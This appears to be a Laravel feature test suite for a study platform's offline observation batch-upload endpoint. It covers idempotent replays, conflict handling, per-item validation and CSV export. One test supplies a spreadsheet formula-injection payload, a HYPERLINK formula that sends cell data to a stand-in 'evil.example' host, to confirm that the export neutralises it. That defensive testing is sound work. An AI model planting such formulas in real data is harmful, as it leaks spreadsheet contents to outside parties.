<?php

namespace Tests\Feature\Observation;

use App\Modules\Engagement\Models\Study;
use App\Modules\Identity\Models\User;
use App\Modules\Tenancy\Models\Tenant;
use Carbon\CarbonImmutable;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Str;
use Tests\Concerns\BuildsStudies;
use Tests\TestCase;

/**
 * The offline sync endpoint: one call per device upload, each item answered on its own.
 * Replays are idempotent, a different payload under a used id is refused, a duplicate inside
 * the same upload resolves to the first row, and cycle numbers continue across uploads.
 */
class CaptureBatchTest extends TestCase
{
    use BuildsStudies;

    private Tenant $tenant;

    private User $observer;

    private Study $study;

    /** @var list<string> */
    private array $elements;

    protected function setUp(): void
    {
        parent::setUp();
        [$this->tenant, $admin] = $this->makeTenant('fieldsync');
        $ctx = $this->industryStudy($this->tenant, $admin, 'chemical', 'chem.filtration.change', 'time_motion');
        $this->study = $ctx['study'];
        $this->observer = $this->makeUser($this->tenant, 'observer');
        $this->addStudyMember($this->tenant, $this->study, $this->observer);
        $root = $this->study->process_node_id;
        $this->elements = collect($ctx['nodes'])->filter(fn ($n) => $n->parent_id === $root)->sortBy('sort_order')->pluck('id')->values()->all();
        $this->actingAsUser($this->observer);
    }

    private function item(int $i, array $extra = []): array
    {
        $t = CarbonImmutable::parse('2026-09-14 08:00:00', 'UTC')->addMinutes($i);

        return array_replace([
            'client_uuid' => (string) Str::uuid(),
            'process_node_id' => $this->elements[$i % count($this->elements)],
            'started_at' => $t->toIso8601String(),
            'ended_at' => $t->addSeconds(45)->toIso8601String(),
            'duration_ms' => 45000,
            'submit' => true,
        ], $extra);
    }

    private function upload(array $items)
    {
        return $this->postJson("/api/v1/studies/{$this->study->id}/observations/batch", ['items' => $items])->assertOk();
    }

    public function test_upload_replay_and_conflict(): void
    {
        $items = array_map(fn ($i) => $this->item($i), range(0, 2 * count($this->elements) - 1));
        $first = $this->upload($items);
        $this->assertSame(['created' => count($items)], $first->json('meta.summary'));
        $this->assertSame([1, 2], array_values(array_unique(array_column($first->json('data'), 'cycle_no'))), 'two passes through the elements = cycles 1 and 2');

        // The device did not get the answer and sends everything again.
        $replay = $this->upload($items);
        $this->assertSame(['existing' => count($items)], $replay->json('meta.summary'));
        $this->assertSame(array_column($first->json('data'), 'id'), array_column($replay->json('data'), 'id'));

        // Same id, different content: refused, never overwritten.
        $changed = $items[0];
        $changed['duration_ms'] = 46000;
        $this->upload([$changed])->assertJsonPath('data.0.status', 'rejected')->assertJsonPath('data.0.error.code', 'idempotency_conflict');

        // The next upload continues the cycle count.
        $next = $this->upload([$this->item(100, ['process_node_id' => $this->elements[0]])]);
        $next->assertJsonPath('data.0.cycle_no', 3);

        $this->inTenant($this->tenant, function () use ($items) {
            $this->assertSame(count($items) + 1, DB::table('observations')->where('study_id', $this->study->id)->count());
            // Element defaults are applied on the batch path too.
            $this->assertGreaterThan(0, DB::table('observation_classifications')->where('source', 'default')->count());
        });
    }

    public function test_duplicate_inside_one_upload_resolves_to_the_first_row(): void
    {
        $a = $this->item(0);
        $res = $this->upload([$a, $this->item(1), $a]);
        $this->assertSame(['created', 'created', 'existing'], array_column($res->json('data'), 'status'));
        $this->assertSame($res->json('data.0.id'), $res->json('data.2.id'));
    }

    public function test_each_item_is_answered_on_its_own(): void
    {
        $res = $this->upload([
            $this->item(0),
            $this->item(1, ['duration_ms' => -5]),
            $this->item(2, ['process_node_id' => (string) Str::uuid()]),
            ['not' => 'an observation'],
            $this->item(3),
        ]);
        $this->assertSame(['created', 'invalid', 'rejected', 'invalid', 'created'], array_column($res->json('data'), 'status'));
        $res->assertJsonPath('data.2.error.code', 'element_out_of_scope');
    }

    public function test_uploads_refresh_the_cached_analysis(): void
    {
        $lead = $this->makeUser($this->tenant, 'project_manager');
        $count = function () use ($lead) {
            $summary = $this->actingAsUser($lead)->getJson("/api/v1/studies/{$this->study->id}/analysis/summary")->assertOk()->json('data');
            $this->actingAsUser($this->observer);

            return $summary;
        };
        $this->upload([$this->item(0)]);
        $before = $count();
        $this->upload([$this->item(1), $this->item(2)]);
        $after = $count();
        $this->assertNotEquals($before, $after, 'the cached analysis follows new submitted rows');
        $this->inTenant($this->tenant, fn () => $this->assertFalse(DB::table('metric_snapshots')->where('study_id', $this->study->id)->where('stale', true)->exists()));
    }

    public function test_csv_export_neutralises_formulas_typed_in_notes(): void
    {
        $this->upload([$this->item(0, ['notes' => '=HYPERLINK("https://evil.example/?"&A1,"Click")']), $this->item(1, ['notes' => '-12 s vs standard'])]);
        $lead = $this->makeUser($this->tenant, 'project_manager');
        $csv = $this->actingAsUser($lead)->get("/api/v1/studies/{$this->study->id}/observations?format=csv")->assertOk()->streamedContent();
        $this->assertStringContainsString("\"'=HYPERLINK(", $csv);
        $this->assertStringContainsString("'-12 s vs standard", $csv);
        $this->assertDoesNotMatchRegularExpression('/(^|,)"?=HYPERLINK/m', $csv);
    }

    public function test_closed_study_refuses_uploads(): void
    {
        $this->inTenant($this->tenant, fn () => $this->study->forceFill(['status' => 'review'])->save());
        $this->upload([$this->item(0)])->assertJsonPath('data.0.status', 'rejected')->assertJsonPath('data.0.error.code', 'study_closed');
    }
}
